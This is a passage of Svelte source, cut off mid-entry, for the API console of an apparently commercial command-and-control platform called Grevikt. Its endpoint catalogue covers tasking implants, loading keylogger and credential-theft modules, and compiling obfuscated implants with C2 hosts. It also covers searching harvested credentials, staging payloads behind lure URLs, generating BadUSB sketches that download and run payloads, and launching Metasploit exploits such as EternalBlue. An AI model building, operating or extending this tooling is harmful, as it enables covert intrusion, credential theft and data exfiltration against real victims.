<script>
  import { onMount } from 'svelte'
  import { authUser } from '../lib/stores.js'

  let apiKey = ''
  let baseUrl = ''
  let activeCategory = 'sessions'
  let expandedId = null
  let results = {}   // id -> { loading, status, body, elapsed }

  $: isAdmin    = ['admin', 'owner'].includes($authUser?.role)
  $: isOperator = ['operator', 'support', 'admin', 'owner'].includes($authUser?.role)

  onMount(() => {
    baseUrl = location.origin
  })

  const METHOD_COLOR = {
    GET:    '#4ade80',
    POST:   '#60a5fa',
    PUT:    '#f59e0b',
    PATCH:  '#f59e0b',
    DELETE: '#ef4444',
  }

  // ── Endpoint catalog ────────────────────────────────────────────────────────
  const ENDPOINTS = [
    // ── Sessions ──
    {
      id: 'sessions-list', cat: 'sessions',
      method: 'GET', path: '/api/sessions',
      title: 'List Sessions',
      desc: 'Your sessions. Live and dead, all of them. Includes state, platform, last seen.',
      scope: 'sessions',
      params: [],
    },
    {
      id: 'sessions-command', cat: 'sessions',
      method: 'POST', path: '/api/sessions/{session_id}/command',
      title: 'Send Command',
      desc: 'Queue up a task for a session. cmd is the module name (shell, keylogger, screenshot, etc). args is the argument string. Implant picks it up on next check-in.',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session UUID' },
        { name: 'cmd',        in: 'body', type: 'text', required: true, placeholder: 'shell' },
        { name: 'args',       in: 'body', type: 'text', required: false, placeholder: 'whoami' },
      ],
    },
    {
      id: 'sessions-bulk-cmd', cat: 'sessions',
      method: 'POST', path: '/api/sessions/bulk/command',
      title: 'Bulk Command',
      desc: 'Push the same task to a list of sessions at once. Fans out to all of them. Good when you need something from everywhere fast.',
      scope: 'sessions',
      params: [
        { name: 'session_ids', in: 'body', type: 'textarea', required: true,  placeholder: '["id1","id2"]' },
        { name: 'cmd',         in: 'body', type: 'text',     required: true,  placeholder: 'shell' },
        { name: 'args',        in: 'body', type: 'text',     required: false, placeholder: 'whoami' },
      ],
    },
    {
      id: 'sessions-queue', cat: 'sessions',
      method: 'GET', path: '/api/sessions/{session_id}/queue',
      title: 'Command Queue',
      desc: 'Commands sitting in the queue, waiting for the implant to check in and pick them up.',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session UUID' },
      ],
    },
    {
      id: 'sessions-caps', cat: 'sessions',
      method: 'GET', path: '/api/sessions/{session_id}/capabilities',
      title: 'Capabilities',
      desc: 'What this implant can actually do. Compiled modules and their current state.',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session UUID' },
      ],
    },
    {
      id: 'sessions-tags-get', cat: 'sessions',
      method: 'GET', path: '/api/sessions/{session_id}/tags',
      title: 'Get Tags',
      desc: 'Tags on this session. Name them however you track things in your ops.',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session UUID' },
      ],
    },
    {
      id: 'sessions-tags-add', cat: 'sessions',
      method: 'POST', path: '/api/sessions/{session_id}/tags',
      title: 'Add Tag',
      desc: 'Tag a session. Free-form string. Tag multiple sessions the same way and they group together.',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true,  placeholder: 'session UUID' },
        { name: 'tag',        in: 'body', type: 'text', required: true,  placeholder: 'target-corp' },
      ],
    },
    {
      id: 'sessions-tags-del', cat: 'sessions',
      method: 'DELETE', path: '/api/sessions/{session_id}/tags/{tag}',
      title: 'Remove Tag',
      desc: 'Take a tag off a session.',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session UUID' },
        { name: 'tag',        in: 'path', type: 'text', required: true, placeholder: 'target-corp' },
      ],
    },
    {
      id: 'sessions-notes-get', cat: 'sessions',
      method: 'GET', path: '/api/sessions/{session_id}/notes',
      title: 'Get Notes',
      desc: 'Operator notes for this session. Running log of what you or the team has observed.',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session UUID' },
      ],
    },
    {
      id: 'sessions-notes-add', cat: 'sessions',
      method: 'POST', path: '/api/sessions/{session_id}/notes',
      title: 'Add Note',
      desc: 'Write something down about this session. Appends to the log, does not overwrite.',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true,  placeholder: 'session UUID' },
        { name: 'text',       in: 'body', type: 'textarea', required: true, placeholder: 'Initial foothold via phish, DA not yet reached' },
      ],
    },
    {
      id: 'sessions-load', cat: 'sessions',
      method: 'POST', path: '/api/sessions/{session_id}/load',
      title: 'Load Module',
      desc: 'Push a module into a live session. It picks it up on the next check-in.',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true,  placeholder: 'session UUID' },
        { name: 'module',     in: 'body', type: 'text', required: true,  placeholder: 'keylogger' },
        { name: 'args',       in: 'body', type: 'text', required: false, placeholder: '' },
      ],
    },
    {
      id: 'sessions-delete', cat: 'sessions',
      method: 'DELETE', path: '/api/sessions',
      title: 'Delete Sessions',
      desc: 'Clean dead sessions out of the database. Live implants are not affected.',
      scope: 'sessions',
      params: [
        { name: 'session_ids', in: 'body', type: 'textarea', required: true, placeholder: '["id1","id2"]' },
      ],
    },

    // ── Builds ──
    {
      id: 'builds-list', cat: 'builds',
      method: 'GET', path: '/api/builds',
      title: 'List Builds',
      desc: 'All your compiled implants, newest first.',
      scope: 'builds',
      params: [],
    },
    {
      id: 'builds-modules', cat: 'builds',
      method: 'GET', path: '/api/modules',
      title: 'List Modules',
      desc: 'Every post-exploitation module available on this server.',
      scope: 'builds',
      params: [],
    },
    {
      id: 'builds-restrictions', cat: 'builds',
      method: 'GET', path: '/api/build/restrictions',
      title: 'Build Restrictions',
      desc: 'What your license tier actually lets you build. OS targets, available modules, build count ceiling.',
      scope: 'builds',
      params: [],
    },
    {
      id: 'builds-presets-list', cat: 'builds',
      method: 'GET', path: '/api/builds/presets',
      title: 'List Presets',
      desc: 'Build configs you have saved. Good for reusing setups across ops without starting from scratch each time.',
      scope: 'builds',
      params: [],
    },
    {
      id: 'builds-create', cat: 'builds',
      method: 'POST', path: '/api/build',
      title: 'Create Build',
      desc: 'Compile an implant. Body below is the full schema. Most fields have sane defaults so you only have to touch what matters for your op. Comes back with build_id and download_url on success. Compile logs stream at /api/builds/{id}/log.',
      scope: 'builds',
      params: [],
      rawBody: JSON.stringify({
        name: "implant",
        target: {
          os: "windows",
          arch: "x64",
          libc: "glibc"
        },
        transport: "tcp",
        c2_host: "gate.example.com",
        c2_port: 4444,
        c2_exfil_port: 4445,
        http_port: 8443,
        http_auth_token: "",
        dns_domain: "",
        dns_server: "",
        ws_port: 8765,
        smb_host: "",
        smb_pipe: "grvt",
        deaddrop_url: "",
        deaddrop_key: "",
        fallback_transports: [
          {
            type: "http",
            host: "fallback.example.com",
            port: 443,
            http_port: 443
          }
        ],
        sleep_interval: 500,
        jitter_percent: 10,
        kill_date: "",
        capabilities: [
          { name: "keylogger", runs_in_loop: true },
          { name: "screenshot", runs_in_loop: true },
          { name: "recon", runs_in_loop: false },
          { name: "credentials", runs_in_loop: false },
          { name: "clipboard", runs_in_loop: true },
          { name: "files", runs_in_loop: false }
        ],
        execution: {
          output_format: "exe",
          persistence: false,
          hidden: false,
          request_admin: false,
          static_link: false,
          linux_anti_debug: true,
          linux_harden: true
        },
        obfuscation: {
          ollvm: false,
          cfg_flatten: false,
          bogus_cf: false,
          substitution: false,
          string_obf: false,
          api_hashing: false,
          pe_crypter: false,
          pe_crypter_opts: {
            staged: false,
            loader_type: "basic",
            sleep_check: true,
            loader_sleep_obf: false,
            loader_legit_calls: false,
            sleep_ms: 0,
            hidden: true
          },
          string_encryption: false,
          control_flow: false,
          resource_obf: false
        },
        disguise: null,
        android: null,
        offline_buffer: {
          enabled: false,
          max_mb: 50,
          path_windows: "",
          path_linux: ""
        },
        offline_mode: false
      }, null, 2),
    },
    {
      id: 'builds-delete', cat: 'builds',
      method: 'DELETE', path: '/api/builds/{build_id}',
      title: 'Delete Build',
      desc: 'Delete a build record and its compiled files. Does not affect implants already deployed.',
      scope: 'builds',
      params: [
        { name: 'build_id', in: 'path', type: 'text', required: true, placeholder: 'build UUID' },
      ],
    },

    // ── Exfil ──
    {
      id: 'exfil-sessions', cat: 'exfil',
      method: 'GET', path: '/api/exfil/sessions',
      title: 'Exfil by Session',
      desc: 'File tree of everything received, grouped by session. Good for seeing what came in from where.',
      scope: 'exfil',
      params: [],
    },
    {
      id: 'exfil-list', cat: 'exfil',
      method: 'GET', path: '/api/exfil/list',
      title: 'List Exfil Files',
      desc: 'Everything received, flat list with metadata. Filter by session or tag if you need to.',
      scope: 'exfil',
      params: [
        { name: 'session_id', in: 'query', type: 'text', required: false, placeholder: 'filter by session' },
        { name: 'tag',        in: 'query', type: 'text', required: false, placeholder: 'CREDS_CHROME' },
        { name: 'limit',      in: 'query', type: 'text', required: false, placeholder: '100' },
      ],
    },
    {
      id: 'exfil-delete', cat: 'exfil',
      method: 'DELETE', path: '/api/exfil/file/{rel_path}',
      title: 'Delete File',
      desc: 'Remove a specific exfil file off the server.',
      scope: 'exfil',
      params: [
        { name: 'rel_path', in: 'path', type: 'text', required: true, placeholder: 'session_id/CREDS_CHROME.json' },
      ],
    },

    // ── Loot ──
    {
      id: 'loot-list', cat: 'loot',
      method: 'GET', path: '/api/loot',
      title: 'List Loot',
      desc: 'All parsed credential and loot records. Paginated.',
      scope: 'loot',
      params: [
        { name: 'limit',  in: 'query', type: 'text', required: false, placeholder: '50' },
        { name: 'offset', in: 'query', type: 'text', required: false, placeholder: '0' },
      ],
    },
    {
      id: 'loot-search', cat: 'loot',
      method: 'GET', path: '/api/loot/credentials/search',
      title: 'Search Credentials',
      desc: 'Search across everything harvested. Domain, username, service, whatever you are hunting.',
      scope: 'loot',
      params: [
        { name: 'q',      in: 'query', type: 'text', required: true,  placeholder: 'gmail.com' },
        { name: 'limit',  in: 'query', type: 'text', required: false, placeholder: '50' },
      ],
    },
    {
      id: 'loot-get', cat: 'loot',
      method: 'GET', path: '/api/loot/{loot_id}',
      title: 'Get Loot Item',
      desc: 'Single loot record by ID.',
      scope: 'loot',
      params: [
        { name: 'loot_id', in: 'path', type: 'text', required: true, placeholder: 'loot UUID' },
      ],
    },

    // ── Playbooks ──
    {
      id: 'pb-list', cat: 'playbooks',
      method: 'GET', path: '/api/playbooks',
      title: 'List Playbooks',
      desc: 'All your saved playbooks.',
      scope: 'sessions',
      params: [],
    },
    {
      id: 'pb-examples', cat: 'playbooks',
      method: 'GET', path: '/api/playbooks/examples',
      title: 'Example Playbooks',
      desc: 'Bundled examples. Worth a look if you are putting your own together.',
      scope: 'sessions',
      params: [],
    },
    {
      id: 'pb-create', cat: 'playbooks',
      method: 'POST', path: '/api/playbooks',
      title: 'Create Playbook',
      desc: 'Save a playbook. steps is a JSON array of {cmd, args} objects that run in order against the target session.',
      scope: 'sessions',
      params: [
        { name: 'name',  in: 'body', type: 'text',     required: true,  placeholder: 'Initial Recon' },
        { name: 'steps', in: 'body', type: 'textarea', required: true,  placeholder: '[{"cmd":"shell","args":"whoami"}]' },
      ],
    },
    {
      id: 'pb-run', cat: 'playbooks',
      method: 'POST', path: '/api/playbooks/{pb_id}/run/{session_id}',
      title: 'Run Playbook',
      desc: 'Run a playbook on a live session. Steps execute sequentially in order.',
      scope: 'sessions',
      params: [
        { name: 'pb_id',      in: 'path', type: 'text', required: true, placeholder: 'playbook UUID' },
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session UUID' },
      ],
    },
    {
      id: 'pb-delete', cat: 'playbooks',
      method: 'DELETE', path: '/api/playbooks/{pb_id}',
      title: 'Delete Playbook',
      desc: 'Remove a playbook.',
      scope: 'sessions',
      params: [
        { name: 'pb_id', in: 'path', type: 'text', required: true, placeholder: 'playbook UUID' },
      ],
    },

    // ── Schedules ──
    {
      id: 'sched-list', cat: 'schedules',
      method: 'GET', path: '/api/schedules',
      title: 'List Schedules',
      desc: 'All active recurring commands.',
      scope: 'sessions',
      params: [],
    },
    {
      id: 'sched-create', cat: 'schedules',
      method: 'POST', path: '/api/schedules',
      title: 'Create Schedule',
      desc: 'Set a command to repeat on an interval. interval_secs controls how often. Screenshots every 60, recon every 300, whatever cadence you want.',
      scope: 'sessions',
      params: [
        { name: 'session_id',    in: 'body', type: 'text', required: true,  placeholder: 'session UUID' },
        { name: 'cmd',           in: 'body', type: 'text', required: true,  placeholder: 'shell' },
        { name: 'args',          in: 'body', type: 'text', required: false, placeholder: 'whoami' },
        { name: 'interval_secs', in: 'body', type: 'text', required: true,  placeholder: '300' },
      ],
    },
    {
      id: 'sched-delete', cat: 'schedules',
      method: 'DELETE', path: '/api/schedules/{sched_id}',
      title: 'Delete Schedule',
      desc: 'Cancel a recurring command.',
      scope: 'sessions',
      params: [
        { name: 'sched_id', in: 'path', type: 'text', required: true, placeholder: 'schedule UUID' },
      ],
    },

    // ── Gates ──
    {
      id: 'gates-health', cat: 'gates',
      method: 'GET', path: '/api/gates/health',
      title: 'Gate Health',
      desc: 'Last heartbeat for every registered gate. Shows which relay nodes are alive.',
      scope: 'sessions',
      params: [],
    },
    {
      id: 'gates-check', cat: 'gates',
      method: 'POST', path: '/api/gates/health/check',
      title: 'Check Gate',
      desc: 'Force a health ping to a specific gate right now instead of waiting for the next heartbeat cycle.',
      scope: 'sessions',
      params: [
        { name: 'gate_id', in: 'body', type: 'text', required: true, placeholder: 'gate UUID' },
      ],
    },

    // ── Relay ──
    {
      id: 'relay-list', cat: 'relay',
      method: 'GET', path: '/api/relay/list',
      title: 'List Relays',
      desc: 'All compiled relay binaries.',
      scope: 'builds',
      params: [],
    },
    {
      id: 'relay-generate', cat: 'relay',
      method: 'POST', path: '/api/relay/generate',
      title: 'Generate Relay',
      desc: 'Compile a relay binary. Listens on listen_host:listen_port and tunnels traffic upstream to your gate. Drop it on an intermediary host to chain your infrastructure.',
      scope: 'builds',
      params: [
        { name: 'listen_host',    in: 'body', type: 'text', required: true,  placeholder: '0.0.0.0' },
        { name: 'listen_port',    in: 'body', type: 'text', required: true,  placeholder: '8443' },
        { name: 'upstream_host',  in: 'body', type: 'text', required: true,  placeholder: 'gate.example.com' },
        { name: 'upstream_port',  in: 'body', type: 'text', required: false, placeholder: '443' },
        { name: 'target_os',      in: 'body', type: 'text', required: false, placeholder: 'linux' },
      ],
    },
    {
      id: 'relay-delete', cat: 'relay',
      method: 'DELETE', path: '/api/relay/{build_id}',
      title: 'Delete Relay',
      desc: 'Delete a relay build.',
      scope: 'builds',
      params: [
        { name: 'build_id', in: 'path', type: 'text', required: true, placeholder: 'relay build UUID' },
      ],
    },

    // ── Delivery ──
    {
      id: 'delivery-payloads', cat: 'delivery',
      method: 'GET', path: '/api/payload/list',
      title: 'List Payloads',
      desc: 'Delivery payloads currently hosted on the server.',
      scope: 'builds',
      params: [],
    },
    {
      id: 'delivery-stage', cat: 'delivery',
      method: 'POST', path: '/api/stage',
      title: 'Stage Payload',
      desc: 'Stage a build for delivery. Links it into the lure system so you have a URL to hand out that serves the payload.',
      scope: 'builds',
      params: [
        { name: 'build_id', in: 'body', type: 'text', required: true, placeholder: 'build UUID' },
        { name: 'os',       in: 'body', type: 'text', required: false, placeholder: 'windows' },
      ],
    },

    // ── BadUSB ──
    {
      id: 'badusb-builds', cat: 'badusb',
      method: 'GET', path: '/api/badusb/builds',
      title: 'Builds for BadUSB',
      desc: 'Builds available to use as BadUSB payloads.',
      scope: null,
      params: [],
    },
    {
      id: 'badusb-boards', cat: 'badusb',
      method: 'GET', path: '/api/badusb/boards',
      title: 'Supported Boards',
      desc: 'All supported boards. Leonardo, Digispark, and others.',
      scope: null,
      params: [],
    },
    {
      id: 'badusb-generate', cat: 'badusb',
      method: 'POST', path: '/api/badusb/generate',
      title: 'Generate Sketch',
      desc: 'Generate a sketch for a board. Give it a payload URL and target OS and it outputs code that downloads and runs the payload on plug-in.',
      scope: null,
      params: [
        { name: 'target_os',     in: 'body', type: 'text', required: true,  placeholder: 'windows' },
        { name: 'payload_url',   in: 'body', type: 'text', required: true,  placeholder: 'https://your-server/dl/TOKEN' },
        { name: 'board',         in: 'body', type: 'text', required: false, placeholder: 'leonardo' },
        { name: 'method',        in: 'body', type: 'text', required: false, placeholder: 'curl' },
        { name: 'delay_before',  in: 'body', type: 'text', required: false, placeholder: '1000' },
        { name: 'delay_between', in: 'body', type: 'text', required: false, placeholder: '100' },
      ],
    },

    // ── Auth / Account ──
    {
      id: 'auth-me', cat: 'auth',
      method: 'GET', path: '/api/auth/me',
      title: 'Current User',
      desc: 'Your profile, role, and API key list.',
      scope: 'settings',
      params: [],
    },
    {
      id: 'auth-notifs', cat: 'auth',
      method: 'GET', path: '/api/auth/notifications',
      title: 'Notifications',
      desc: 'Recent notifications for your account. Archive completions, alerts, system messages.',
      scope: null,
      params: [
        { name: 'limit', in: 'query', type: 'text', required: false, placeholder: '25' },
      ],
    },

    // ── Admin ──
    {
      id: 'admin-users-list', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/users',
      title: 'List Users',
      desc: 'All accounts registered on the server.',
      params: [],
    },
    {
      id: 'admin-users-create', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/users/create',
      title: 'Create User',
      desc: 'Provision a new account. Role defaults to operator if you leave it out. Valid roles: operator, support, admin, owner.',
      params: [
        { name: 'username', in: 'body', type: 'text', required: true,  placeholder: 'operator1' },
        { name: 'password', in: 'body', type: 'text', required: true,  placeholder: 'strongpassword' },
        { name: 'role',     in: 'body', type: 'text', required: false, placeholder: 'operator' },
      ],
    },
    {
      id: 'admin-users-delete', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/users/{user_id}',
      title: 'Delete User',
      desc: 'Permanently delete an account and its data. No undo on this one.',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user UUID' },
      ],
    },
    {
      id: 'admin-perms-get', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/users/{user_id}/permissions',
      title: 'Get Permissions',
      desc: 'Quota and capability settings for a user. Build limits, session limits, feature flags.',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user UUID' },
      ],
    },
    {
      id: 'admin-perms-patch', cat: 'admin', adminOnly: true,
      method: 'PATCH', path: '/api/admin/users/{user_id}/permissions',
      title: 'Update Permissions',
      desc: 'Change limits or flags for a user. Only send the fields you want to change.',
      params: [
        { name: 'user_id',     in: 'path', type: 'text', required: true,  placeholder: 'user UUID' },
        { name: 'max_builds',  in: 'body', type: 'text', required: false, placeholder: '100' },
        { name: 'max_sessions',in: 'body', type: 'text', required: false, placeholder: '20' },
        { name: 'msf_enabled', in: 'body', type: 'text', required: false, placeholder: 'true' },
      ],
    },
    {
      id: 'admin-licenses-list', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/licenses',
      title: 'List Licenses',
      desc: 'All issued license keys.',
      params: [],
    },
    {
      id: 'admin-licenses-create', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/license/create',
      title: 'Issue License',
      desc: 'Generate a new license key for an org. Tier controls which features open up.',
      params: [
        { name: 'org',      in: 'body', type: 'text', required: true,  placeholder: 'Acme Corp' },
        { name: 'tier',     in: 'body', type: 'text', required: false, placeholder: 'pro' },
        { name: 'template', in: 'body', type: 'text', required: false, placeholder: 'windows_only' },
        { name: 'seats',    in: 'body', type: 'text', required: false, placeholder: '5' },
        { name: 'days',     in: 'body', type: 'text', required: false, placeholder: '30' },
      ],
    },
    {
      id: 'admin-announcements', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/announcements',
      title: 'Post Announcement',
      desc: 'Broadcast to all users. Shows in the UI until dismissed. Use type warning for anything that needs attention.',
      params: [
        { name: 'title',   in: 'body', type: 'text',     required: true, placeholder: 'Maintenance tonight' },
        { name: 'content', in: 'body', type: 'textarea', required: true, placeholder: 'Server going down at 22:00 UTC for upgrades.' },
        { name: 'type',    in: 'body', type: 'text',     required: false, placeholder: 'warning' },
      ],
    },

    // ── Exploit / MSF ──
    {
      id: 'msf-ensure', cat: 'exploit',
      method: 'POST', path: '/api/exploit/msf/ensure',
      title: 'Start MSF Instance',
      desc: 'Boot msfrpcd for your user. Does nothing if it is already up. Call this first before anything else MSF related.',
      params: [],
    },
    {
      id: 'msf-status', cat: 'exploit',
      method: 'GET', path: '/api/exploit/msf/status',
      title: 'MSF Status',
      desc: 'Check if your MSF instance is up and accepting connections.',
      params: [],
    },
    {
      id: 'msf-tunnel-start', cat: 'exploit',
      method: 'POST', path: '/api/exploit/tunnel/start',
      title: 'Start Tunnel',
      desc: 'Open an MSF reverse tunnel through a live Grevikt session. LHOST and LPORT get chosen automatically based on the session gate.',
      params: [
        { name: 'session_id',   in: 'body', type: 'text', required: true,  placeholder: 'Grevikt session UUID' },
        { name: 'payload_type', in: 'body', type: 'text', required: false, placeholder: 'windows/x64/meterpreter/reverse_tcp' },
      ],
    },
    {
      id: 'msf-tunnel-status', cat: 'exploit',
      method: 'GET', path: '/api/exploit/tunnel/{session_id}/status',
      title: 'Tunnel Status',
      desc: 'Check tunnel state for a session. Comes back as pending, active, or dead.',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'Grevikt session UUID' },
      ],
    },
    {
      id: 'msf-tunnel-stop', cat: 'exploit',
      method: 'DELETE', path: '/api/exploit/tunnel/{session_id}',
      title: 'Stop Tunnel',
      desc: 'Kill the MSF handler for a session and tear down the relay.',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'Grevikt session UUID' },
      ],
    },
    {
      id: 'msf-sessions-list', cat: 'exploit',
      method: 'GET', path: '/api/exploit/sessions',
      title: 'List MSF Sessions',
      desc: 'Active Meterpreter and shell sessions in your MSF instance.',
      params: [],
    },
    {
      id: 'msf-sessions-cmd', cat: 'exploit',
      method: 'POST', path: '/api/exploit/sessions/{id}/command',
      title: 'Run MSF Command',
      desc: 'Send a command to an active Meterpreter session.',
      params: [
        { name: 'id',  in: 'path', type: 'text', required: true, placeholder: 'MSF session ID (integer)' },
        { name: 'cmd', in: 'body', type: 'text', required: true, placeholder: 'sysinfo' },
      ],
    },
    {
      id: 'msf-sessions-output', cat: 'exploit',
      method: 'GET', path: '/api/exploit/sessions/{id}/output',
      title: 'Read MSF Output',
      desc: 'Read buffered output from a Meterpreter session since the last poll.',
      params: [
        { name: 'id', in: 'path', type: 'text', required: true, placeholder: 'MSF session ID (integer)' },
      ],
    },
    {
      id: 'msf-sessions-kill', cat: 'exploit',
      method: 'DELETE', path: '/api/exploit/sessions/{id}',
      title: 'Kill MSF Session',
      desc: 'Terminate a Meterpreter session.',
      params: [
        { name: 'id', in: 'path', type: 'text', required: true, placeholder: 'MSF session ID (integer)' },
      ],
    },
    {
      id: 'msf-modules-search', cat: 'exploit',
      method: 'GET', path: '/api/exploit/modules',
      title: 'Search Modules',
      desc: 'Search the module library. Filter by keyword, type (exploit, auxiliary, post), and platform.',
      params: [
        { name: 'q',        in: 'query', type: 'text', required: false, placeholder: 'eternal' },
        { name: 'type',     in: 'query', type: 'text', required: false, placeholder: 'exploit' },
        { name: 'platform', in: 'query', type: 'text', required: false, placeholder: 'windows' },
      ],
    },
    {
      id: 'msf-modules-info', cat: 'exploit',
      method: 'GET', path: '/api/exploit/modules/{path}',
      title: 'Module Info',
      desc: 'Full details on a module. Description, all options, CVE refs.',
      params: [
        { name: 'path', in: 'path', type: 'text', required: true, placeholder: 'exploit/windows/smb/ms17_010_eternalblue' },
      ],
    },
    {
      id: 'msf-launch', cat: 'exploit',
      method: 'POST', path: '/api/exploit/launch',
      title: 'Launch Module',
      desc: 'Run a module with the given options. LHOST and LPORT get auto filled for tunnel backed modules.',
      params: [
        { name: 'module',  in: 'body', type: 'text',     required: true,  placeholder: 'exploit/windows/smb/ms17_010_eternalblue' },
        { name: 'options', in: 'body', type: 'textarea', required: false, placeholder: '{"RHOSTS":"10.0.0.5","RPORT":"445"}' },
      ],
    },
    {
      id: 'msf-console-create', cat: 'exploit',
      method: 'POST', path: '/api/exploit/console',
      title: 'Create Console',
      desc: 'Spawn a new msfconsole instance. Returns a console ID you write to and read from.',
      params: [],
    },
    {
      id: 'msf-console-write', cat: 'exploit',
      method: 'POST', path: '/api/exploit/console/{id}/write',
      title: 'Write to Console',
      desc: 'Send a command string to a console instance.',
      params: [
        { name: 'id',   in: 'path', type: 'text', required: true, placeholder: 'console ID' },
        { name: 'data', in: 'body', type: 'text', required: true, placeholder: 'use exploit/multi/handler\n' },
      ],
    },
    {
      id: 'msf-console-read', cat: 'exploit',
      method: 'GET', path: '/api/exploit/console/{id}/read',
      title: 'Read Console',
      desc: 'Poll console output since the last read. Call in a loop and it feels like a real terminal.',
      params: [
        { name: 'id', in: 'path', type: 'text', required: true, placeholder: 'console ID' },
      ],
    },
    {
      id: 'msf-console-destroy', cat: 'exploit',
      method: 'DELETE', path: '/api/exploit/console/{id}',
      title: 'Destroy Console',
      desc: 'Kill a console instance and free the resources.',
      params: [
        { name: 'id', in: 'path', type: 'text', required: true, placeholder: 'console ID' },
      ],
    },
    {
      id: 'msf-payload-generate', cat: 'exploit',
      method: 'POST', path: '/api/exploit/payload/generate',
      title: 'Generate Payload',
      desc: 'Generate a standalone payload binary. Meterpreter EXE, ELF, whatever format you need. Returns raw bytes.',
      params: [
        { name: 'payload',  in: 'body', type: 'text', required: true,  placeholder: 'windows/x64/meterpreter/reverse_tcp' },
        { name: 'format',   in: 'body', type: 'text', required: false, placeholder: 'exe' },
        { name: 'options',  in: 'body', type: 'textarea', required: false, placeholder: '{"LPORT":4444}' },
      ],
    },
    {
      id: 'msf-payload-stage', cat: 'exploit',
      method: 'POST', path: '/api/exploit/payload/stage',
      title: 'Stage Payload',
      desc: 'Generate a payload and host it as a one-time delivery URL through the Grevikt lure system. Optionally tie it to an existing session.',
      params: [
        { name: 'payload',    in: 'body', type: 'text', required: true,  placeholder: 'windows/x64/meterpreter/reverse_tcp' },
        { name: 'format',     in: 'body', type: 'text', required: false, placeholder: 'exe' },
        { name: 'session_id', in: 'body', type: 'text', required: false, placeholder: 'Grevikt session UUID (optional)' },
      ],
    },
    {
      id: 'msf-lhost', cat: 'exploit',
      method: 'GET', path: '/api/exploit/lhost-recommendation',
      title: 'LHOST Recommendation',
      desc: 'What LHOST to use for a given session. Pulls the gate address so MSF routes back correctly.',
      params: [
        { name: 'session_id', in: 'query', type: 'text', required: false, placeholder: 'Grevikt session UUID' },
      ],
    },
    {
      id: 'msf-vulns', cat: 'exploit',
      method: 'GET', path: '/api/exploit/vulns',
      title: 'MSF Vulnerabilities',
      desc: 'Vulnerabilities from your MSF database, scoped to your user.',
      params: [],
    },
    {
      id: 'msf-creds', cat: 'exploit',
      method: 'GET', path: '/api/exploit/creds',
      title: 'MSF Credentials',
      desc: 'Credentials captured in your MSF database.',
      params: [],
    },
    {
      id: 'msf-loot-import', cat: 'exploit',
      method: 'POST', path: '/api/exploit/loot/import',
      title: 'Import to Loot DB',
      desc: 'Push MSF vulns or creds into the Grevikt loot database. Optionally link them to a session.',
      params: [
        { name: 'session_id', in: 'body', type: 'text',     required: false, placeholder: 'Grevikt session UUID (optional)' },
        { name: 'items',      in: 'body', type: 'textarea', required: true,  placeholder: '[{"kind":"cred","data":{...}}]' },
      ],
    },
    {
      id: 'topology', cat: 'exploit',
      method: 'GET', path: '/api/topology',
      title: 'Network Topology',
      desc: 'Full infrastructure graph. C2 node, all gates, all sessions, edges between them. Powers the topology view on the Exploit page.',
      params: [],
    },
    // ── Campaigns ──
    {
      id: 'campaigns-list', cat: 'campaigns',
      method: 'GET', path: '/api/campaigns',
      title: 'List Campaigns',
      desc: 'Your campaigns. Admins see all campaigns; operators see only campaigns they are a member of.',
      params: [],
    },
    {
      id: 'campaigns-create', cat: 'campaigns',
      method: 'POST', path: '/api/campaigns',
      title: 'Create Campaign',
      desc: 'Create a new campaign. The caller becomes its first admin member.',
      params: [
        { name: 'name',        in: 'body', type: 'text',     required: true,  placeholder: 'Acme Corp — Q4' },
        { name: 'description', in: 'body', type: 'text',     required: false, placeholder: 'Optional description' },
      ],
    },
    {
      id: 'campaigns-get-active', cat: 'campaigns',
      method: 'GET', path: '/api/campaigns/active',
      title: 'Get Active Campaign',
      desc: 'Returns the caller\'s currently active campaign (the one scoping the session/build/loot views), or null if none is set.',
      params: [],
    },
    {
      id: 'campaigns-set-active', cat: 'campaigns',
      method: 'PUT', path: '/api/campaigns/active',
      title: 'Set Active Campaign',
      desc: 'Set your active campaign. Pass null for campaign_id to clear it (view all). Must be a member of the campaign.',
      params: [
        { name: 'campaign_id', in: 'body', type: 'text', required: false, placeholder: 'campaign UUID or leave empty to clear' },
      ],
    },
    {
      id: 'campaigns-get', cat: 'campaigns',
      method: 'GET', path: '/api/campaigns/{campaign_id}',
      title: 'Get Campaign',
      desc: 'Get a single campaign by ID. Returns 404 if you are not a member.',
      params: [
        { name: 'campaign_id', in: 'path', type: 'text', required: true, placeholder: 'campaign UUID' },
      ],
    },
    {
      id: 'campaigns-update', cat: 'campaigns',
      method: 'PUT', path: '/api/campaigns/{campaign_id}',
      title: 'Update Campaign',
      desc: 'Rename or re-describe a campaign. Requires admin role within the campaign.',
      params: [
        { name: 'campaign_id', in: 'path', type: 'text', required: true,  placeholder: 'campaign UUID' },
        { name: 'name',        in: 'body', type: 'text', required: true,  placeholder: 'New name' },
        { name: 'description', in: 'body', type: 'text', required: false, placeholder: 'New description' },
      ],
    },
    {
      id: 'campaigns-delete', cat: 'campaigns',
      method: 'DELETE', path: '/api/campaigns/{campaign_id}',
      title: 'Delete Campaign',
